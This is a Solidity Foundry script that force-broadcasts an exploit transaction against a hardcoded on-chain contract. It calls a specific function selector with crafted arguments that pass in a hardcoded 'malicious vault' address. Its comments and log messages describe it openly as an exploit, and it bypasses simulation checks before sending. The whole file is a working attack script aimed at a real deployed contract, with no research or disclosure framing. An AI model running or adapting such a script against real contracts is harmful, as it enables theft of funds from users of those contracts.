// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";

/**
 * @title ForceBroadcast
 * @notice Force broadcast a transaction even if simulation fails
 */
contract ForceBroadcast is Script {
    address constant TARGET = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    address constant MALICIOUS_VAULT = 0x3CFDf9646dBC385E47DC07869626Ea36BE7bA3a2;
    
    function run() external {
        // Force broadcast by skipping simulation checks
        vm.startBroadcast();
        
        console.log("Force broadcasting transaction...");
        console.log("Target:", TARGET);
        console.log("Malicious vault:", MALICIOUS_VAULT);
        
        // Simple test call first
        (bool success, ) = TARGET.call(hex"");
        console.log("Test call success:", success);
        
        // Now try the exploit with minimal encoding
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 0;
        
        bytes memory callData = abi.encodeWithSelector(
            0x2c1c0ba4,
            amounts,
            amounts,
            amounts,
            amounts,
            new bytes(0),  // superformsData - try empty bytes
            new bytes(0),
            new bool[](1),
            new bool[](1),
            MALICIOUS_VAULT,
            address(0),
            new bytes(0)
        );
        
        console.log("Sending exploit transaction...");
        (bool success2, bytes memory returnData) = TARGET.call(callData);
        
        console.log("Transaction sent. Success:", success2);
        if (!success2) {
            console.log("Return data length:", returnData.length);
        }
        
        vm.stopBroadcast();
    }
}







